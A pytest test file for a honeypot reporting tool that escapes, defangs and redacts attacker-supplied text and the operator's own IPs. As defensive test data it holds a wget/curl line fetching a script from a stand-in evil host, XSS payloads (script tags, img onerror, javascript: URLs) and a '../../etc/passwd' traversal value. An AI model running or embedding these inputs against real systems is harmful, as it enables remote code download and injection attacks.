import re
import shutil
from pathlib import Path

import pandas as pd
import pytest

from analysis.load import MARKERS, load_events
from analysis.report import (_TECH, GEO_CAPTION, MAP_CAPTION, MARKER_LOGINS, SCAN_NOTE, MAX_FIELD, _actor_label, _weekly,
                             baseline,
                             build_report, honeypot_ips, marker_ips, safe, scrub, tty_path, week_label)

FIXTURE = Path(__file__).parent / "fixtures/cowrie_events.jsonl"
T = pd.Timestamp("2026-12-05T10:00:00Z")


def _ips(labels=("known_malicious",)):
    return pd.DataFrame([{
        "ip": f"198.51.100.{i}", "asn": 64500 + i, "country": "NL", "as_name": "EXAMPLE-AS", "label": lab,
        "label_sources": ["greynoise"], "sessions": 1, "first_seen": T, "last_seen": T, "returns": 0,
        "max_gap_hours": 0.0, "scanned_ports": [],
    } for i, lab in enumerate(labels, 1)])


def _sessions(rows):
    base = {"session": "s", "src_ip": "198.51.100.1", "start": T, "end": T, "client_version": "SSH-2.0-Go",
            "hassh": "h", "logins": [("root", "123456", False)], "commands": [], "ttylog": None,
            "tty_duplicate": False, "is_validation": False, "validation_label": None,
            "campaign_id": "Cabc12345", "techniques": ["T1110.001"],
            "actor_label": "no_interaction", "actor_confidence": "high"}
    return pd.DataFrame([{**base, "session": f"s{i}", **r} for i, r in enumerate(rows)])


def _campaigns(**kw):
    row = {"campaign_id": "Cabc12345", "kind": "login", "hassh": "h", "client_version": "SSH-2.0-Go",
           "sessions": 1, "ips": 1, "first_seen": T, "last_seen": T, "top_usernames": ["root"],
           "shared_credential_lists": [], "techniques": ["T1110.001"], "example_commands": []}
    return pd.DataFrame([{**row, **kw}])


def _scans():
    return pd.DataFrame([{"srcaddr": "198.51.100.1", "ports": [2375, 6379], "first_seen": T, "last_seen": T,
                          "packets": 4, "rejected": 2}])


NO_SCANS = pd.DataFrame({"ip": pd.Series(dtype=str), "time": pd.Series(dtype="datetime64[us, UTC]")})
WINDOW = {"run_start": T, "data_end": T, "scan_seen": NO_SCANS}  # the new required arguments


def _report(sessions=None, ips=None, campaigns=None, **kw):
    kw = {**WINDOW, **kw}
    return build_report(**kw,
        baseline={"seconds_to_first_login_attempt": 30.0, "attempts_24h": 3, "distinct_ips_24h": 1},
        ips=_ips() if ips is None else ips, scans=_scans(),
        sessions=_sessions([{}]) if sessions is None else sessions,
        campaigns=_campaigns() if campaigns is None else campaigns, td_sha="0123abc")


def test_scrub_removes_own_ip_and_account():
    text = "from 203.0.113.7 in arn:aws:iam::999988887777:role/x, not 203.0.113.70 or 1999988887777"
    out = scrub(text, "203.0.113.7", "999988887777")
    assert "203.0.113.7 " not in out and "999988887777:" not in out
    assert out.count("[REDACTED]") == 2
    assert "203.0.113.70" in out and "1999988887777" in out  # longer numbers are not touched
    assert scrub(text, None, None) == text


def test_scrub_catches_own_ip_after_defang():
    # The report defangs every IP, so the final text holds the escaped form, not the raw one.
    out = scrub(f"seen from {safe('203.0.113.7')} and {safe('203.0.113.70')}", "203.0.113.7", None)
    assert out.count("[REDACTED]") == 1
    assert "70" in out


def test_scrub_own_ip_next_to_a_dot():
    for text in ("ping 203.0.113.7.", "x.203.0.113.7", f"ping {safe('203.0.113.7.')}", safe("x.203.0.113.7")):
        assert "[REDACTED]" in scrub(text, "203.0.113.7", None), text
    for longer in ("203.0.113.7.5", "5.203.0.113.7", safe("203.0.113.7.5"), safe("5.203.0.113.7")):
        assert "[REDACTED]" not in scrub(longer, "203.0.113.7", None), longer


def test_scrub_takes_a_list_of_own_ips():
    out = scrub("a 203.0.113.7 b 198.51.100.9 c 198.51.100.10", "203.0.113.7, 198.51.100.9", None)
    assert out.count("[REDACTED]") == 2 and "198.51.100.10" in out


def test_scrub_leading_zeros_and_account_separators():
    assert scrub("from 203.000.113.007", "203.0.113.7", None) == "from [REDACTED]"
    for form in ("9999-8888-7777", "9999 8888 7777", "999988887777"):
        assert scrub(f"acct {form} end", None, "999988887777") == "acct [REDACTED] end", form
    assert "[REDACTED]" not in scrub("19999-8888-7777", None, "999988887777")


def test_safe_normalizes_unicode_tricks():
    assert safe("evil\uff0ecom") == "evil\\[.\\]com"                # fullwidth dot
    assert safe("ht\u200btp://x").startswith("hxxp")                 # zero-width space inside the scheme
    for ch in ("\u202e", "\u2028", "\u2029", "\ufeff"):             # RTL override, line/paragraph separator, BOM
        assert ch not in safe(f"a{ch}b")


def test_safe_defangs_every_scheme():
    # A scheme glued to a digit or _ (no word boundary) and a dotless decimal-IP host must not autolink.
    for raw in ("1https://3232235777/x", "_http://3232235777/x", "HtTpS://x", "gopher://x", "ftp://x"):
        out = safe(raw)
        assert "://" not in out and not re.search(r"(?i)https?:", out), (raw, out)
    for raw in ("javascript:alert(1)", "JaVaScRiPt:x", "vbscript:x", "data:text/html,x"):
        assert not re.search(r"(?i)(javascript|vbscript|data):", safe(raw)), raw


def test_no_fingerprint_count_and_shell_limit():
    out = _report(sessions=_sessions([{}, {"campaign_id": None}, {"campaign_id": None}]))
    assert "not grouped: 2" in out
    assert "T1059.004 (Unix shell) is tagged on any session that ran an echo check" in out


def test_campaigns_table_capped():
    rows = [{"campaign_id": f"C{i:08d}", "sessions": i + 1} for i in range(23)]
    out = _report(campaigns=pd.concat([_campaigns(**r) for r in rows], ignore_index=True))
    assert sum(l.startswith("| C") for l in out.splitlines()) == 20
    assert "| C00000022 |" in out and "| C00000002 |" not in out  # biggest kept
    assert "3 smaller campaigns, 6 sessions, not listed" in out  # sessions 1 + 2 + 3
    out = _report(campaigns=pd.concat([_campaigns(**r) for r in rows[:20]], ignore_index=True))
    assert sum(l.startswith("| C") for l in out.splitlines()) == 20 and "not listed" not in out


def test_long_command_list_marked():
    out = _report(campaigns=_campaigns(kind="cmd", example_commands=["a", "b", "c", "d", "e"], commands=8))
    assert "(first 5 of 8 commands)" in out
    assert "first 5 of" not in _report(campaigns=_campaigns(kind="cmd", example_commands=["a"], commands=1))


def test_cut_short_line():
    rows = [dict(campaign_id="Cparent00", kind="cmd", sessions=10, commands=74, prefix_of=None),
            dict(campaign_id="Ckid00001", kind="cmd", sessions=1, commands=53, prefix_of="Cparent00"),
            dict(campaign_id="Ckid00002", kind="cmd", sessions=1, commands=69, prefix_of="Cparent00")]
    out = _report(campaigns=pd.concat([_campaigns(**r) for r in rows], ignore_index=True))
    assert "2 campaigns (2 sessions) are most likely cut-short runs of campaign Cparent00: their commands are its " \
           "first 53–69 of 74, with the same HASSH. Why they stopped is not known." in out
    assert "cut-short" not in _report()


def test_campaign_fields_escaped():
    out = _report(campaigns=_campaigns(campaign_id="C<b>x</b>|y", kind="**k**", techniques=["T1<i>|z"]))
    for bad in ("<b>", "<i>", "**k**", "x</b>|y", "T1<i>|z"):
        assert bad not in out, bad


def test_valid_technique_ids_print_raw():
    out = _report(campaigns=_campaigns(techniques=["T1110.001", "T1059"]))
    assert "T1110.001" in out and "T1059" in out
    assert _TECH.fullmatch("T\u0661\u0661\u0661\u0660") is None  # non-ASCII digits are not an ID
    for bad in ("T1110.001\n", "T1110.001.evil.com"):
        out = _report(campaigns=_campaigns(techniques=[bad]))
        assert bad not in out, bad
        assert "evil.com" not in out


def test_numeric_and_time_fields_fail_closed():
    for bad in ({"sessions": "<b>1</b>"}, {"ips": "1|2"}, {"first_seen": "<script>"}):
        with pytest.raises((ValueError, TypeError)):
            _report(campaigns=_campaigns(**bad))
    bad_scans = pd.DataFrame([{"srcaddr": "198.51.100.1", "ports": ["22<b>"], "first_seen": T, "last_seen": T,
                               "packets": 1, "rejected": 0}])
    with pytest.raises(ValueError):
        build_report(baseline={}, ips=_ips(), scans=bad_scans, sessions=_sessions([{}]),
                     campaigns=_campaigns(), td_sha="x", **WINDOW)


def test_unknown_actor_labels_escaped():
    out = _report(sessions=_sessions([{"actor_label": "<b>x|y", "actor_confidence": "**hi**"}]))
    assert "<b>" not in out and "**hi**" not in out


def test_safe_caps_long_fields():
    out = safe("A" * 1000)
    assert out.endswith("…") and "A" * 201 not in out and "A" * 200 in out


def test_baseline_excludes_own_ips():
    ev = pd.DataFrame([
        {"eventid": "cowrie.login.failed", "timestamp": T + pd.Timedelta(seconds=5), "src_ip": "203.0.113.7", "username": "root"},
        {"eventid": "cowrie.login.failed", "timestamp": T + pd.Timedelta(seconds=40), "src_ip": "b", "username": "root"},
    ])
    assert baseline(ev, T.isoformat(), my_ips={"203.0.113.7"})["seconds_to_first_login_attempt"] == 40.0


def test_baseline_from_fixture(tmp_path):
    shutil.copy(FIXTURE, tmp_path / "cowrie.json")
    ev = load_events(str(tmp_path))
    first = ev.loc[ev["eventid"].isin(["cowrie.login.failed", "cowrie.login.success"]), "timestamp"].min()
    t0 = (first - pd.Timedelta(seconds=30)).isoformat()
    b = baseline(ev, t0)
    assert b["seconds_to_first_login_attempt"] == 30


def test_baseline_skips_validation_logins():
    ev = pd.DataFrame([
        {"eventid": "cowrie.login.success", "timestamp": T + pd.Timedelta(seconds=5), "src_ip": "a", "username": "val-script"},
        {"eventid": "cowrie.login.failed", "timestamp": T + pd.Timedelta(seconds=40), "src_ip": "b", "username": "root"},
        {"eventid": "cowrie.login.failed", "timestamp": T + pd.Timedelta(hours=25), "src_ip": "c", "username": "root"},
    ])
    assert baseline(ev, T.isoformat(), my_ips={"a"}) == \
        {"seconds_to_first_login_attempt": 40.0, "attempts_24h": 1, "distinct_ips_24h": 1}


def test_baseline_excludes_marker_ips():
    # An IP that tried an exact marker login is left out entirely, even if it is not in MY_IP:
    # it may be an older operator IP from a validation or lock-down run.
    ev = pd.DataFrame([
        {"eventid": "cowrie.login.failed", "timestamp": T + pd.Timedelta(seconds=5), "src_ip": "x", "username": "val-script"},
        {"eventid": "cowrie.login.failed", "timestamp": T + pd.Timedelta(seconds=7), "src_ip": "x", "username": "root"},
        {"eventid": "cowrie.login.failed", "timestamp": T + pd.Timedelta(seconds=9), "src_ip": "y", "username": "val-zzz"},
    ])
    assert baseline(ev, T.isoformat(), my_ips={"a"}) == \
        {"seconds_to_first_login_attempt": 9.0, "attempts_24h": 1, "distinct_ips_24h": 1}


def test_marker_ips_are_exact_marker_logins_from_any_ip():
    ev = pd.DataFrame([
        {"eventid": "cowrie.login.success", "src_ip": "x", "username": "val-script"},
        {"eventid": "cowrie.login.failed", "src_ip": "y", "username": "val-locked"},
        {"eventid": "cowrie.login.failed", "src_ip": "z", "username": "val-zzz"},
        {"eventid": "cowrie.command.input", "src_ip": "v", "username": "val-human"},
        {"eventid": "cowrie.login.failed", "src_ip": "w", "username": "root"},
    ])
    assert marker_ips(ev) == {"x", "y"}
    assert marker_ips(pd.DataFrame([{"eventid": "cowrie.session.connect", "src_ip": "x"}])) == set()


def test_validation_table_shows_latest_session_per_marker():
    out = _report(sessions=_sessions([
        {"is_validation": True, "validation_label": "script", "start": T + pd.Timedelta(hours=1),
         "actor_label": "script", "actor_confidence": "high"},
        {"is_validation": True, "validation_label": "script", "start": T,
         "actor_label": "human", "actor_confidence": "low"},
    ]))
    assert "likely script (high)" in out and "likely human (low)" not in out


def test_limits_count_foreign_marker_ips_and_unrecorded_deploy():
    out = _report(foreign_marker_ips=3)
    limits = out.split("## Limits", 1)[1]
    assert "tried a validation marker login: 3." in limits
    assert "2026-12-03" in limits
    assert "tried a validation marker login: 0." in _report().split("## Limits", 1)[1]


def test_marker_logins_track_load_markers():
    # A validation marker added only in load.py must still be dropped by the marker rule.
    assert MARKERS < MARKER_LOGINS and MARKER_LOGINS - MARKERS == {"val-locked"}


def test_report_states_zero_threatdefence_matches():
    out = _report()
    assert "ThreatDefence matches: 0" in out
    assert "0123abc" in out


NONE_FOUND = ("No session met the human rule in the wild; this does not show that none took part, and AI agents "
              "cannot be told apart from scripts by timing.")


def test_report_says_none_found_when_no_wild_humans_or_agents():
    out = _report(sessions=_sessions([{"actor_label": "automated", "actor_confidence": "high"}]))
    assert NONE_FOUND in out
    found = _report(sessions=_sessions([{"actor_label": "human", "actor_confidence": "low"}]))
    assert NONE_FOUND not in found


def test_actor_labels_printed_as_likely():
    out = _report(sessions=_sessions([
        {"actor_label": "automated", "actor_confidence": "high"},
        {"is_validation": True, "validation_label": "agent", "actor_label": "ai_agent", "actor_confidence": "low"},
    ]))
    assert "likely automated (high)" in out and "likely ai_agent (low)" in out
    assert "Likely automated (script or agent)" in out
    bare = re.findall(r"(?<!likely )\b(script|ai_agent|human|automated) \((high|low)\)", out)
    assert bare == [], f"label printed without 'likely': {bare}"


def test_attacker_text_escaped_and_defanged():
    evil_cmd = "<script>alert(1)</script> | wget http://evil.example.com/x.sh; curl https://1.2.3.4/a"
    evil_user = "**root**|`x`"
    evil_pw = "pw\n# Injected heading\n<img src=x onerror=alert(1)>"
    out = _report(
        sessions=_sessions([{"logins": [(evil_user, evil_pw, False)], "commands": [evil_cmd]}]),
        campaigns=_campaigns(kind="cmd", top_usernames=[evil_user], example_commands=[evil_cmd],
                             shared_credential_lists=[f"{evil_user}:{evil_pw}"]))
    for bad in ("<script", "<img", "http://", "https://", "evil.example.com", "1.2.3.4", "**root**", "`x`"):
        assert bad not in out, bad
    assert not any(line.lstrip().startswith("# Injected") for line in out.splitlines())
    assert "hxxp[:]//evil[.]example[.]com" in safe("http://evil.example.com").replace("\\", "")
    # Every campaigns-table row keeps the header's column count: no pipe got through.
    rows = [l for l in out.splitlines() if l.startswith("| C")]
    header = next(l for l in out.splitlines() if l.startswith("| campaign"))
    assert rows and all(r.count(" | ") == header.count(" | ") for r in rows)


def test_safe_strips_control_characters():
    assert "\x1b" not in safe("a\x1b[31mred\x07") and "\x07" not in safe("a\x1b[31mred\x07")


def test_safe_cut_leaves_no_partial_ip():
    out = scrub(safe("A" * 190 + "203.0.113.7"), "203.0.113.7", None)
    assert out.endswith("…") and "203" not in out and "113" not in out


def test_safe_wraps_dollar_so_github_renders_no_math():
    # GitHub reads $...$ as TeX math; every $ sits in its own span (none left bare).
    # Checked with GitHub's renderer (gh api markdown): \\$x\\$ and &#36;x&#36; still render as math.
    for raw in ("$x$", "$$x+y$$", "$`x`$", "echo $((1*2+3)) $HOME", "a" * (MAX_FIELD - 1) + "$x$"):
        out = safe(raw)
        # the last case is cut at MAX_FIELD: one $ survives the cut, the span stays whole
        assert out.count("<span>$</span>") == min(raw.count("$"), 1 if len(raw) > MAX_FIELD else 9)
        assert "$" not in out.replace("<span>$</span>", "")


def test_safe_does_not_entity_encode_quotes():
    out = safe("it's \"x\" & <b>")
    assert "it's" in out and '"x"' in out and "&amp;" in out and "&lt;b&gt;" in out and "&#" not in out


def test_scrub_marker_is_visible_markdown():
    assert scrub("from 203.0.113.7", "203.0.113.7", None) == "from [REDACTED]"


def test_honeypot_ips_from_every_deploy():
    meta = {"launch_time": "x", "deploys": [
        {"instance_id": "i-1", "launch_time": "x", "private_ip": "10.0.0.5", "public_ip": "203.0.113.5"},
        {"instance_id": "i-2", "launch_time": "y", "private_ip": "10.0.0.6", "public_ip": None},
    ]}
    assert honeypot_ips(meta) == {"10.0.0.5", "203.0.113.5", "10.0.0.6"}
    assert honeypot_ips(meta, private_only=True) == {"10.0.0.5", "10.0.0.6"}


def test_tty_path_only_for_a_sha256_name():
    name = "ab" * 32
    assert tty_path(name) == f"data/tty/{name}"
    for bad in (None, "", "../../etc/passwd", "AB" * 32, name + "/x", "ab" * 31, name + "\n"):
        assert tty_path(bad) is None, bad


def test_scrub_catches_dashed_hostnames():
    for host, ip in (("ec2-203-0-113-7.compute-1.amazonaws.com", "203.0.113.7"), ("ip-10-42-0-5", "10.42.0.5")):
        out = scrub(safe(host), ip, None)
        assert "[REDACTED]" in out and "113" not in out.replace("compute", ""), (host, out)
    assert "[REDACTED]" not in scrub(safe("ec2-203-0-113-70"), "203.0.113.7", None)


def test_actor_section_names_rules_and_counts_exec():
    out = _report(sessions=_sessions([{"actor_label": "exec", "actor_confidence": None}] * 2 + [{}] +
                                     [{"actor_label": "unknown", "actor_confidence": "low", "tty_duplicate": True}]))
    actors = out.split("## Actors", 1)[1].split("## Limits", 1)[0]
    assert "| exec, not labelled | 2 |" in actors and "likely exec" not in out
    assert "unknown because the session's input matched an earlier session's: 1." in actors
    assert "adapted from Piet et al. (USENIX Security 2023), tuned on benign users, not validated here" in actors
    assert "a person who pastes one long command among typed ones can be labelled automated" in actors
    assert "a bot sending one key every 0.2 s or slower is labelled human" in actors
    assert "Validation sessions have not run: the classify() thresholds are uncalibrated starting values." in actors
    assert "calibrated on" not in out


def test_actor_label_helper():
    from types import SimpleNamespace
    from analysis.ttylog import Chunk
    row = lambda **kw: SimpleNamespace(**{"tty_duplicate": False, "commands": [], "is_validation": False, **kw})
    burst = [Chunk(i * 0.5, "in", c) for i, c in enumerate([b"uname -a\r", b"whoami\r", b"ls -la\r"])]
    assert _actor_label(row(commands=["ls"]), []) == ("unknown", "low", True)  # events hold commands, TTY none
    assert _actor_label(row(), []) == ("no_interaction", "high", True)
    assert _actor_label(row(), [None]) == ("unknown", "low", False)
    assert _actor_label(row(tty_duplicate=True), burst) == ("unknown", "low", True)
    assert _actor_label(row(), burst)[0] == "automated"  # wild: the adapted rules
    assert _actor_label(row(is_validation=True), burst)[0] == "script"  # validation: the spec classifier


# --- Cut-off line, countries section, map and weekly grids (all synthetic) ---

def _ts(day, hour=12):
    return pd.Timestamp(f"{day}T{hour:02d}:00:00Z")


def _seen(*rows):
    """rows: (ip, day) -> the seen frame _weekly takes."""
    return pd.DataFrame({"ip": [ip for ip, _ in rows], "time": [_ts(d) for _, d in rows]})


def _grid(seen, country, start="2026-12-07", end="2026-12-21"):
    """Default: weeks of 12-07 and 12-14 covered fully; the data end opens a third, part week (12-21)."""
    return _weekly(seen, country, _ts(start, 0), _ts(end, 0))


def test_cut_off_line_is_line_3():
    lines = _report(data_end=pd.Timestamp("2026-12-15T14:19:00Z")).splitlines()
    assert lines[2] == "Data to 2026-12-15 UTC. The honeypot is still collecting; this report is updated weekly."


def test_week_label_crosses_the_year_by_monday():
    for day in pd.date_range("2026-12-28", "2027-01-03 23:00", freq="7h", tz="UTC"):
        assert week_label(day) == "w/c 2026-12-28"
    assert week_label(_ts("2027-01-04", 0)) == "w/c 2027-01-04"
    assert week_label(pd.Timestamp("2026-12-27T23:59:59Z")) == "w/c 2026-12-21"


def test_one_ip_light_shade_zero_dot():
    big = {f"10.0.0.{j}": "DE" for j in range(8)}  # the max is 8, so 1 IP is under a quarter of it
    grid = _grid(_seen(("198.51.100.1", "2026-12-08"), *[(ip, "2026-12-09") for ip in big]),
                 {"198.51.100.1": "NL", **big})
    assert grid[2] == "| DE | 8 █ | · | · |"
    grid = [grid[0], grid[1], grid[3]]
    assert grid[0] == "| country | w/c 2026-12-07 | w/c 2026-12-14 | w/c 2026-12-21\\* |"
    assert grid[1] == "|---|---:|---:|---:|"
    assert grid[2] == "| NL | 1 ░ | · | · |"


def test_part_weeks_starred_full_weeks_not():
    grid = _grid(_seen(("198.51.100.1", "2026-12-08")), {"198.51.100.1": "NL"}, start="2026-12-04", end="2026-12-15")
    assert grid[0] == "| country | w/c 2026-11-30\\* | w/c 2026-12-07 | w/c 2026-12-14\\* |"


def test_ip_in_two_weeks_counts_in_both():
    grid = _grid(_seen(("198.51.100.1", "2026-12-08"), ("198.51.100.1", "2026-12-09"), ("198.51.100.1", "2026-12-15")),
                 {"198.51.100.1": "NL"})
    assert grid[2] == "| NL | 1 █ | 1 █ | · |"


def test_shades_by_quarter_other_capped_and_unknown_never_ranked():
    country, rows = {}, []
    for i, code in enumerate("AB AC AD AE AF AG AH AI AJ AK AL AM".split()):  # 12 countries, AB largest (8 IPs)
        for j in range(8 - min(i, 6)):
            ip = f"10.{i}.0.{j}"
            country[ip] = code
            rows.append((ip, "2026-12-08"))
    for j in range(20):  # the largest group has no country
        country[f"10.99.0.{j}"] = ""
        rows.append((f"10.99.0.{j}", "2026-12-08"))
    grid = _grid(_seen(*rows), country)
    labels = [line.split(" | ")[0][2:] for line in grid[2:]]
    assert labels == "AB AC AD AE AF AG AH AI AJ AK".split() + ["other", "unknown"]
    cells = {lab: line.split(" | ")[1] for lab, line in zip(labels, grid[2:])}
    # max over every row but other is unknown's 20: 8/20 -> ▒, 2/20 -> ░; other (AL, AM: 4 IPs) shaded on that max
    assert cells["unknown"] == "20 █" and cells["AB"] == "8 ▒" and cells["AK"] == "2 ░" and cells["other"] == "4 ░"


def test_other_above_max_is_capped():
    country = {f"10.0.0.{j}": f"A{chr(65 + j)}" for j in range(11)}  # 11 countries, 1 IP each
    country.update({f"10.1.0.{j}": "ZY" for j in range(5)})  # ZY ranks first with 5
    country.update({f"10.2.0.{j}": f"B{chr(65 + j)}" for j in range(9)})  # pushes many into other
    grid = _grid(_seen(*[(ip, "2026-12-08") for ip in country]), country)
    row = {line.split(" | ")[0][2:]: line.split(" | ")[1] for line in grid[2:]}
    assert row["ZY"] == "5 █" and row["other"].endswith("█") and int(row["other"].split()[0]) > 5


def test_countries_section_map_captions_and_grids():
    sessions = _sessions([
        {"src_ip": "198.51.100.1", "start": _ts("2026-12-08")},
        {"src_ip": "192.0.2.9", "start": _ts("2026-12-08"), "is_validation": True, "validation_label": "script"},
    ])
    ips = pd.concat([_ips(), pd.DataFrame([{**_ips().iloc[0].to_dict(), "ip": "198.51.100.2", "country": "EU"}])],
                    ignore_index=True)
    scan_seen = _seen(("198.51.100.1", "2026-12-09"), ("198.51.100.2", "2026-12-15"))
    out = _report(sessions=sessions, ips=ips, scan_seen=scan_seen, run_start=_ts("2026-12-07", 0),
                  data_end=_ts("2026-12-21", 0))
    sec = out.split("## Countries", 1)[1].split("\n## ", 1)[0]
    assert "all sources (SSH + scans)" in sec
    assert "![World map: IPs per country, all sources](countries.svg)" in sec
    assert MAP_CAPTION in sec and GEO_CAPTION in sec and SCAN_NOTE in sec
    assert "Codes not on the map, with IPs: EU 1." in sec
    ssh, scan = sec.split("IPs that opened an SSH session, per week", 1)[1].split("Scan-only sources, per week", 1)
    assert "| NL | 1 █ | · | · |" in ssh and "| unknown | · | · | · |" in ssh  # the validation IP never counts
    assert "| EU | · | 1 █ | · |" in scan and "| NL |" not in scan  # 198.51.100.1 also opened a session


def test_map_caption_composed_from_the_approved_text():
    assert MAP_CAPTION == (
        "**Geolocation shows hosting location, not the attacker.** The country for each IP is where its address block "
        "is registered, according to Team Cymru. That is often the hosting company's country, not the country of the "
        "person using the server. That person may work through rented servers, VPNs or proxies anywhere. \"Unknown\" "
        "means the IP has no registry country. Each IP is counted once for the whole run, whether it scanned, opened "
        "an SSH session or both. Grey means no IPs.")
    assert GEO_CAPTION.startswith(MAP_CAPTION.split(' "Unknown"')[0]) and "Weeks marked with a star (*)" in GEO_CAPTION
